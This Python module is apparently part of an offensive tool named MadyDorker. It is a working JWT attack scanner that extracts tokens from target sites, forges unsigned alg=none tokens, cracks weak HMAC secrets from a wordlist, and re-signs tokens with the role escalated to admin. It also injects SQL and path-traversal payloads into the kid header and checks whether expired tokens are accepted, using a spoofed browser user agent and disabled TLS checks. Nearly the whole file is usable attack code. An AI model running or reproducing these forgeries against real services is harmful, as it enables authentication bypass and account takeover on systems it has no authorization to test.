"""
MadyDorker v5.0 — JWT (JSON Web Token) Attack Scanner

Tests for:
- Algorithm confusion (RS256 → HS256)
- None algorithm bypass
- Weak HMAC secrets (dictionary attack)
- Key ID (kid) injection (SQLi, path traversal)
- JWK/JWKS spoofing
- Token expiry bypass
- Claim manipulation
"""

import asyncio
import aiohttp
import base64
import hashlib
import hmac
import json
import logging
import re
import struct
import time
from dataclasses import dataclass, field
from typing import List, Optional, Dict, Tuple
from urllib.parse import urlparse

logger = logging.getLogger("madydorker.jwt")


@dataclass
class JWTResult:
    url: str
    vulnerable: bool = False
    technique: str = ""
    original_token: str = ""
    forged_token: str = ""
    confidence: float = 0.0
    details: str = ""


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()


def _b64url_decode(s: str) -> bytes:
    s += '=' * (4 - len(s) % 4)
    return base64.urlsafe_b64decode(s)


def _decode_jwt(token: str) -> Optional[Tuple[dict, dict, str]]:
    """Decode JWT into (header, payload, signature_b64)."""
    parts = token.split('.')
    if len(parts) != 3:
        return None
    try:
        header = json.loads(_b64url_decode(parts[0]))
        payload = json.loads(_b64url_decode(parts[1]))
        return header, payload, parts[2]
    except Exception:
        return None


def _forge_jwt_none(payload: dict) -> str:
    """Create JWT with alg=none (no signature)."""
    header = {"alg": "none", "typ": "JWT"}
    h = _b64url_encode(json.dumps(header, separators=(',', ':')).encode())
    p = _b64url_encode(json.dumps(payload, separators=(',', ':')).encode())
    return f"{h}.{p}."


def _forge_jwt_hs256(payload: dict, secret: str, header_extra: dict = None) -> str:
    """Create JWT signed with HS256 and given secret."""
    header = {"alg": "HS256", "typ": "JWT"}
    if header_extra:
        header.update(header_extra)
    h = _b64url_encode(json.dumps(header, separators=(',', ':')).encode())
    p = _b64url_encode(json.dumps(payload, separators=(',', ':')).encode())
    signing_input = f"{h}.{p}".encode()
    sig = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
    s = _b64url_encode(sig)
    return f"{h}.{p}.{s}"


# Common weak JWT secrets for dictionary attack
WEAK_SECRETS = [
    "secret", "password", "123456", "jwt_secret", "changeme",
    "test", "key", "admin", "s3cr3t", "supersecret",
    "jwt", "token", "access", "private", "public",
    "1234567890", "abcdefg", "mykey", "hmac", "auth",
    "HS256", "default", "example", "demo", "dev",
]

# JWT-like pattern
JWT_PATTERN = re.compile(r'eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}')


class JWTScanner:
    """JWT vulnerability scanner."""

    def __init__(self, timeout: int = 15, max_concurrent: int = 10,
                 user_agent: str = None, proxy: str = None):
        self.timeout = timeout
        self.semaphore = asyncio.Semaphore(max_concurrent)
        self.user_agent = user_agent or (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36"
        )
        self.proxy = proxy

    async def scan(self, url: str, session: aiohttp.ClientSession,
                   token: str = None) -> List[JWTResult]:
        """Run JWT attack suite.
        
        If token is not provided, attempts to extract one from the page.
        """
        results = []

        # Step 1: Find JWT tokens
        tokens = []
        if token:
            tokens.append(token)
        else:
            tokens = await self._extract_tokens(url, session)

        if not tokens:
            return results

        for jwt_token in tokens[:3]:  # Test max 3 tokens
            decoded = _decode_jwt(jwt_token)
            if not decoded:
                continue
            
            header, payload, sig = decoded
            
            # Test 1: None algorithm bypass
            none_result = await self._test_none_alg(url, session, jwt_token, payload)
            if none_result:
                results.append(none_result)

            # Test 2: Weak secret (HS256 dictionary attack)
            weak_result = self._test_weak_secret(jwt_token, header, payload)
            if weak_result:
                results.append(weak_result)

            # Test 3: Algorithm confusion (RS256 → HS256)
            if header.get("alg", "").startswith("RS"):
                confusion_result = await self._test_alg_confusion(
                    url, session, jwt_token, header, payload
                )
                if confusion_result:
                    results.append(confusion_result)

            # Test 4: kid injection
            if "kid" in header:
                kid_result = await self._test_kid_injection(
                    url, session, jwt_token, header, payload
                )
                if kid_result:
                    results.append(kid_result)

            # Test 5: Expired token still accepted
            exp_result = await self._test_expired_token(url, session, jwt_token, payload)
            if exp_result:
                results.append(exp_result)

        return results

    async def _extract_tokens(self, url: str, session: aiohttp.ClientSession) -> List[str]:
        """Extract JWT tokens from page response (headers, body, cookies)."""
        tokens = []
        try:
            async with self.semaphore:
                async with session.get(
                    url, ssl=False, allow_redirects=True, proxy=self.proxy,
                    timeout=aiohttp.ClientTimeout(total=self.timeout)
                ) as resp:
                    body = await resp.text(errors="ignore")
                    
                    # Check response headers
                    for hname, hval in resp.headers.items():
                        for match in JWT_PATTERN.finditer(hval):
                            tokens.append(match.group())
                    
                    # Check cookies
                    for cookie in resp.cookies.values():
                        for match in JWT_PATTERN.finditer(str(cookie.value)):
                            tokens.append(match.group())
                    
                    # Check body
                    for match in JWT_PATTERN.finditer(body):
                        tokens.append(match.group())

        except Exception as e:
            logger.debug(f"JWT token extraction error: {e}")

        # Deduplicate
        return list(dict.fromkeys(tokens))[:10]

    async def _test_none_alg(self, url: str, session: aiohttp.ClientSession,
                              original_token: str, payload: dict) -> Optional[JWTResult]:
        """Test if server accepts alg=none (unsigned token)."""
        # Modify payload to be admin
        forged_payload = payload.copy()
        forged_payload["exp"] = int(time.time()) + 3600
        if "role" in forged_payload:
            forged_payload["role"] = "admin"
        if "admin" in forged_payload:
            forged_payload["admin"] = True

        # Try multiple none variants
        for alg_val in ["none", "None", "NONE", "nOnE"]:
            header = {"alg": alg_val, "typ": "JWT"}
            h = _b64url_encode(json.dumps(header, separators=(',', ':')).encode())
            p = _b64url_encode(json.dumps(forged_payload, separators=(',', ':')).encode())
            forged = f"{h}.{p}."

            # Get baseline with original token
            base_status, base_len = await self._send_with_token(url, session, original_token)
            # Send forged token
            forge_status, forge_len = await self._send_with_token(url, session, forged)

            if base_status and forge_status:
                # If forged token gets same or better response than original
                if (forge_status < 400 and 
                    (base_status >= 400 or abs(forge_len - base_len) < base_len * 0.5)):
                    return JWTResult(
                        url=url,
                        vulnerable=True,
                        technique=f"JWT none algorithm bypass (alg={alg_val})",
                        original_token=original_token[:50] + "...",
                        forged_token=forged[:50] + "...",
                        confidence=0.85,
                        details="Server accepts unsigned JWT tokens",
                    )

        return None

    def _test_weak_secret(self, token: str, header: dict, payload: dict) -> Optional[JWTResult]:
        """Test if JWT uses a weak HMAC secret (offline dictionary attack)."""
        if header.get("alg") not in ("HS256", "HS384", "HS512"):
            return None

        parts = token.split('.')
        signing_input = f"{parts[0]}.{parts[1]}".encode()
        sig_bytes = _b64url_decode(parts[2])

        alg = header["alg"]
        hash_func = {
            "HS256": hashlib.sha256,
            "HS384": hashlib.sha384,
            "HS512": hashlib.sha512,
        }[alg]

        for secret in WEAK_SECRETS:
            computed = hmac.new(secret.encode(), signing_input, hash_func).digest()
            if hmac.compare_digest(computed, sig_bytes):
                # Found the secret — forge a new token
                forged_payload = payload.copy()
                forged_payload["exp"] = int(time.time()) + 86400
                if "role" in forged_payload:
                    forged_payload["role"] = "admin"
                
                forged = _forge_jwt_hs256(forged_payload, secret)
                return JWTResult(
                    url="",
                    vulnerable=True,
                    technique=f"JWT weak secret ({alg})",
                    original_token=token[:50] + "...",
                    forged_token=forged[:50] + "...",
                    confidence=0.99,
                    details=f"JWT secret cracked: '{secret}'",
                )

        return None

    async def _test_alg_confusion(self, url: str, session: aiohttp.ClientSession,
                                   original_token: str, header: dict,
                                   payload: dict) -> Optional[JWTResult]:
        """Test RS256→HS256 algorithm confusion.
        
        If server uses RS256, try signing with HS256 using the public key.
        This only works if we can find the public key.
        """
        # Try to find JWKS endpoint
        parsed = urlparse(url)
        jwks_paths = [
            "/.well-known/jwks.json",
            "/jwks.json",
            "/.well-known/openid-configuration",
            "/oauth/discovery/keys",
        ]

        for path in jwks_paths:
            jwks_url = f"{parsed.scheme}://{parsed.netloc}{path}"
            try:
                async with self.semaphore:
                    async with session.get(
                        jwks_url, ssl=False, proxy=self.proxy,
                        timeout=aiohttp.ClientTimeout(total=5)
                    ) as resp:
                        if resp.status == 200:
                            body = await resp.text(errors="ignore")
                            if '"keys"' in body or '"kty"' in body:
                                return JWTResult(
                                    url=url,
                                    vulnerable=False,
                                    technique="JWT JWKS endpoint exposed",
                                    confidence=0.50,
                                    details=f"JWKS at {jwks_url} — alg confusion may be possible",
                                )
            except Exception:
                continue

        return None

    async def _test_kid_injection(self, url: str, session: aiohttp.ClientSession,
                                   original_token: str, header: dict,
                                   payload: dict) -> Optional[JWTResult]:
        """Test kid (Key ID) header injection — SQLi or path traversal."""
        kid_payloads = [
            # SQLi in kid
            ("' UNION SELECT 'secret' -- ", "secret", "kid_sqli"),
            # Path traversal to known file
            ("../../dev/null", "", "kid_path_null"),
            ("../../../dev/null", "", "kid_path_null2"),
            # Use /dev/null as key (empty key)
            ("/dev/null", "", "kid_devnull"),
        ]

        for kid_val, signing_key, technique in kid_payloads:
            forged_payload = payload.copy()
            forged_payload["exp"] = int(time.time()) + 3600

            forged = _forge_jwt_hs256(
                forged_payload, signing_key,
                header_extra={"kid": kid_val}
            )

            base_status, base_len = await self._send_with_token(url, session, original_token)
            forge_status, forge_len = await self._send_with_token(url, session, forged)

            if forge_status and forge_status < 400:
                return JWTResult(
                    url=url,
                    vulnerable=True,
                    technique=f"JWT kid injection ({technique})",
                    original_token=original_token[:50] + "...",
                    forged_token=forged[:50] + "...",
                    confidence=0.80,
                    details=f"kid={kid_val}",
                )

        return None

    async def _test_expired_token(self, url: str, session: aiohttp.ClientSession,
                                   original_token: str, payload: dict) -> Optional[JWTResult]:
        """Test if server accepts expired tokens (exp not validated)."""
        if "exp" not in payload:
            return None
        
        # Check if token is already expired
        if payload["exp"] > time.time():
            return None  # Token not expired yet, can't test
        
        # If we got here, token IS expired — test if server still accepts it
        status, _ = await self._send_with_token(url, session, original_token)
        if status and status < 400:
            return JWTResult(
                url=url,
                vulnerable=True,
                technique="JWT expired token accepted",
                original_token=original_token[:50] + "...",
                confidence=0.70,
                details=f"Token expired at {payload['exp']} but still accepted",
            )

        return None

    async def _send_with_token(self, url: str, session: aiohttp.ClientSession,
                                token: str) -> Tuple[Optional[int], int]:
        """Send request with JWT token in Authorization header. Returns (status, body_len)."""
        headers = {
            "User-Agent": self.user_agent,
            "Authorization": f"Bearer {token}",
        }
        try:
            async with self.semaphore:
                async with session.get(
                    url, headers=headers, ssl=False,
                    allow_redirects=True, proxy=self.proxy,
                    timeout=aiohttp.ClientTimeout(total=self.timeout)
                ) as resp:
                    body = await resp.text(errors="ignore")
                    return resp.status, len(body)
        except Exception:
            return None, 0
